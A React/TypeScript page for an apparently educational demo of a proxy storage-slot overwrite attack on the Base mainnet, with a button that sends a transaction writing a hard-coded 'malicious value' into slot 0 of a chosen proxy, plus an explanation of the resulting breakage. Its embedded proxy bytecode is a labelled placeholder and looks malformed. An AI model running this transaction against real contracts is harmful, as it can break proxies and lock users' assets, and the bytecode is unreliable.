'use client'

import { ConnectButton } from '@rainbow-me/rainbowkit'
import { useAccount, useSendTransaction, useWaitForTransactionReceipt } from 'wagmi'
import { encodeFunctionData } from 'viem'
import { useState, useEffect } from 'react'

const IMPLEMENTATION_ADDRESS = '0x93fa871935584d52e514b7dae789850e302dce7c' as `0x${string}`
const MALICIOUS_VALUE = '0x6cb49491eca33dc5a17f4181bee4f791c15cf6f29c2ffae658dc145007d8764d' as `0x${string}`

// Proxy bytecode (this will be compiled from SafeProxy.sol)
// For now, we'll use a placeholder. Users should deploy via Hardhat and provide the address.
// Or we can use wagmi to deploy with this bytecode
const PROXY_BYTECODE = '0x608060405234801561001057600080fd5b50600436106100365760003560e01c8063522acbc61461003b5780635c60da1b1461005e575b600080fd5b610049600436038101610029565b5060020b180161015156007c565b6040516100a9565b6040518080602001604052806000815250602091505080518201919050600190910190610071565b005b60008060018111151561007257600080fd5b60018111151561008157600080fd5b7f50726f78792e20696d706c656d656e746174696f6e206e6f74207365742e0000005a038261093fa871935584d52e514b7dae789850e302dce7c9085905190819003902090565b60408051918252519081900360200190f35b600080fd5b6100bc905b827201066324b67b6ccaa36ba47f1c0b72c1c59ba4c4b34ea36fe5d1e9eaf1cd98c45c48a5a1c0a90865b604051905080850960009052816001600160a01b03167f08c379a0000000000000000000000000000000000000000000000000000000006000908152505060405180601f01601f1916602001820160405280156100de5781602001600182028036833780820191505090505b50600019016000908152602090815260408090819020805460ff1916600117905590516001600160e01b031960e085901b1681526001600160a01b03928316600482015291166024820152604401600080516020600183016040526000815291508051820191905090600a90849060026100ef565b5061009c90565b90565b5090565b826001600160a01b03167f08c379a0000000000000000000000000000000000000000000000000000000006000908152505060405180601f01601f1916602001820160405280156101e457816020016001820280368337808201915050905050600019016000908152602090815260408090819020805460ff1916600117905590516001600160e01b031960e085901b1681526001600160a01b03928316600482015291166024820152604401600080516020600183016040526000815291508051820191905090600a90849060026100ef565b50600090565b60006102049190565b90565b826001600160a01b031660001b90565b826001600160a01b03167f08c379a0000000000000000000000000000000000000000000000000000000006000908152505060405180601f01601f1916602001820160405280156102a257816020016001820280368337808201915050905050600019016000908152602090815260408090819020805460ff1916600117905590516001600160e01b031960e085901b1681526001600160a01b03928316600482015291166024820152604401600080516020600183016040526000815291508051820191905090600a90849060026100ef565b506000908152602090815260409020805460ff1916905560208201527f08c379a0000000000000000000000000000000000000000000000000000000006080526001600160e01b031960e085901b1681526001600160a01b03928316600482015291166024820152604401600080516020600183016040526000815291508051820191905090600a90849060026100ef565b506000908152602090815260409020805460ff1916905560208201527f08c379a0000000000000000000000000000000000000000000000000000000006080526001600160e01b031960e085901b1681526001600160a01b03928316600482015291166024820152604401600080516020600183016040526000815291508051820191905090600a90849060026100ef565b506000908152602090815260409020805460ff1916905560208201527f08c379a000000000000000000000000000000000000000000000000000000000' as `0x${string}`

export default function Home() {
  const { address, isConnected, chainId } = useAccount()
  const [deployedProxy, setDeployedProxy] = useState<`0x${string}` | null>(null)
  const [attackExecuted, setAttackExecuted] = useState(false)
  const [deployTxHash, setDeployTxHash] = useState<`0x${string}` | undefined>(undefined)
  const [isDeploying, setIsDeploying] = useState(false)

  const { sendTransactionAsync } = useSendTransaction()
  
  const { isLoading: isConfirming, isSuccess: isConfirmed, data: receipt } = useWaitForTransactionReceipt({ 
    hash: deployTxHash 
  })

  // Extract deployed contract address from receipt
  useEffect(() => {
    if (receipt && receipt.contractAddress && !deployedProxy) {
      setDeployedProxy(receipt.contractAddress as `0x${string}`)
    }
  }, [receipt, deployedProxy])

  // Contract ABIs
  const maliciousABI = [
    {
      inputs: [{ internalType: 'bytes32', name: '_value', type: 'bytes32' }],
      name: 'setValue',
      outputs: [],
      stateMutability: 'nonpayable',
      type: 'function'
    }
  ] as const

  const handleDeployProxy = async () => {
    try {
      setIsDeploying(true)
      
      // Note: In a production environment, you would compile the contract and get the actual bytecode
      // For now, we'll show an alert asking users to deploy via Hardhat
      alert(`To deploy the proxy contract:\n\n1. Run: npx hardhat run scripts/deploy.ts --network base\n2. Copy the deployed address\n3. Enter it below\n\nOr use Hardhat to get the bytecode first.`)
      
      handleDeployProxyManual()
    } catch (error: any) {
      alert(`Deployment failed: ${error.message}`)
    } finally {
      setIsDeploying(false)
    }
  }

  const handleDeployProxyManual = async () => {
    // Prompt user for proxy address
    const proxyAddress = prompt('Enter the deployed proxy address:') as `0x${string}`
    if (proxyAddress && proxyAddress.startsWith('0x') && proxyAddress.length === 42) {
      setDeployedProxy(proxyAddress)
    } else {
      alert('Invalid address format')
    }
  }

  const attackContract = async () => {
    if (!deployedProxy) {
      alert('Please deploy a proxy first!')
      return
    }

    try {
      // Encode the malicious setValue call
      const callData = encodeFunctionData({
        abi: maliciousABI,
        functionName: 'setValue',
        args: [MALICIOUS_VALUE]
      })

      await sendTransactionAsync({
        to: deployedProxy,
        data: callData,
      })

      setAttackExecuted(true)
    } catch (error: any) {
      alert(`Attack failed: ${error.message}`)
    }
  }

  const handleCheckStorage = () => {
    if (!deployedProxy) return
    
    const basescanUrl = `https://basescan.org/address/${deployedProxy}#readContract`
    alert(`To check storage slot 0, visit:\n${basescanUrl}\n\nStorage Slot 0:\nBefore attack: ${IMPLEMENTATION_ADDRESS}\nAfter attack: ${MALICIOUS_VALUE.substring(0, 20)}...`)
  }

  return (
    <div className="container">
      <div className="header">
        <h1>🔓 Proxy Implementation Upgrade Attack Demo</h1>
        <p>Demonstrate a proxy storage slot overwrite attack on Base Mainnet</p>
      </div>

      <div style={{ display: 'flex', justifyContent: 'center', marginBottom: '2rem' }}>
        <ConnectButton />
      </div>

      {!isConnected && (
        <div className="info-box">
          Please connect your wallet to continue. Make sure you're on Base Mainnet (Chain ID: 8453).
        </div>
      )}

      {isConnected && chainId !== 8453 && (
        <div className="info-box" style={{ background: '#ffebee', borderLeftColor: '#f44336' }}>
          ⚠️ Please switch to Base Mainnet (Chain ID: 8453) in your wallet.
        </div>
      )}

      {isConnected && (
        <div>
          <div className="section">
            <h2>1️⃣ Deploy Proxy Contract</h2>
            <div className="info-box">
              <p><strong>Legitimate Implementation Address:</strong></p>
              <div className="address">{IMPLEMENTATION_ADDRESS}</div>
              <p style={{ marginTop: '0.5rem', fontSize: '0.9rem' }}>
                This implementation will be stored in storage slot 0 of the proxy.
              </p>
            </div>
            <div className="button-group">
              <button 
                className="button" 
                onClick={handleDeployProxy}
                disabled={isDeploying}
              >
                {isDeploying ? 'Deploying...' : '🚀 Deploy Proxy to Base'}
              </button>
              <button 
                className="button" 
                onClick={handleDeployProxyManual}
              >
                Or Enter Existing Address
              </button>
            </div>
            
            {deployTxHash && (
              <div className="info-box" style={{ marginTop: '1rem', background: isConfirmed ? '#e8f5e9' : '#fff9c4' }}>
                <p><strong>Transaction Hash:</strong></p>
                <div className="address">{deployTxHash}</div>
                {isConfirmed && receipt?.contractAddress && (
                  <>
                    <p style={{ marginTop: '0.5rem' }}><strong>✓ Deployed at:</strong></p>
                    <div className="address">{receipt.contractAddress}</div>
                  </>
                )}
              </div>
            )}
            
            {deployedProxy && (
              <div className="info-box" style={{ marginTop: '1rem', background: '#e3f2fd' }}>
                <p><strong>Deployed Proxy:</strong></p>
                <div className="address">{deployedProxy}</div>
              </div>
            )}
          </div>

          {deployedProxy && (
            <>
              <div className="section">
                <h2>2️⃣ Verify Initial Storage</h2>
                <div className="info-box">
                  <p>Before the attack, storage slot 0 contains the implementation address.</p>
                </div>
                <button className="button" onClick={handleCheckStorage}>
                  Check Storage Slot 0
                </button>
                <div className="info-box" style={{ marginTop: '1rem', background: '#fff9c4', borderLeftColor: '#fbc02d' }}>
                  <p><strong>Expected initial value:</strong></p>
                  <div className="address">Slot 0: {IMPLEMENTATION_ADDRESS}</div>
                </div>
              </div>

              <div className="section">
                <h2>3️⃣ Demonstrate Malicious Upgrade</h2>
                <div className="info-box" style={{ background: '#ffebee', borderLeftColor: '#f44336' }}>
                  <p><strong>⚠️ Malicious Value to Inject:</strong></p>
                  <div className="address">{MALICIOUS_VALUE}</div>
                  <p style={{ marginTop: '0.5rem', fontSize: '0.9rem', color: '#c62828', fontWeight: 'bold' }}>
                    This attack attempts to overwrite storage slot 0, corrupting the implementation pointer in the proxy.
                  </p>
                </div>
                <div className="button-group">
                  <button 
                    className="button button-danger" 
                    onClick={attackContract}
                    disabled={attackExecuted}
                  >
                    {attackExecuted ? '✓ Attack Executed' : '🚨 Execute Malicious Upgrade'}
                  </button>
                </div>
                {attackExecuted && (
                  <div className="info-box" style={{ background: '#ffebee', marginTop: '1rem' }}>
                    ⚠️ Attack executed! The storage slot 0 should now be overwritten with the malicious value.
                  </div>
                )}
              </div>

              <div className="section">
                <h2>4️⃣ Verify Compromised Storage</h2>
                <div className="info-box">
                  <p>After the attack, check storage slot 0 again using BaseScan.</p>
                  <p style={{ marginTop: '0.5rem', fontSize: '0.9rem' }}>
                    The storage slot should now contain the malicious value instead of the implementation address.
                  </p>
                </div>
                <div className="info-box" style={{ marginTop: '1rem', background: '#e8f5e9', borderLeftColor: '#4caf50' }}>
                  <p><strong>Expected compromised value:</strong></p>
                  <div className="address">Slot 0: {MALICIOUS_VALUE}</div>
                </div>
                <button className="button" onClick={handleCheckStorage}>
                  Check Storage Slot 0 Again
                </button>
              </div>

              <div className="section">
                <h2>📚 Attack Explanation</h2>
                <div className="info-box">
                  <h3 style={{ marginBottom: '0.5rem' }}>How This Attack Works:</h3>
                  <ol style={{ marginLeft: '1.5rem', fontSize: '0.95rem' }}>
                    <li>The proxy stores its implementation address in storage slot 0</li>
                    <li>A malicious contract with a <code>setValue</code> function uses <code>sstore(0, maliciousValue)</code></li>
                    <li>This overwrites storage slot 0, corrupting the implementation pointer</li>
                    <li>The proxy can no longer delegate calls correctly</li>
                  </ol>
                  <h3 style={{ marginTop: '1rem', marginBottom: '0.5rem' }}>Real-World Impact:</h3>
                  <ul style={{ marginLeft: '1.5rem', fontSize: '0.95rem' }}>
                    <li>Proxy becomes unusable</li>
                    <li>All contract functionality breaks</li>
                    <li>Assets may become permanently locked</li>
                  </ul>
                </div>
              </div>
            </>
          )}
        </div>
      )}
    </div>
  )
}
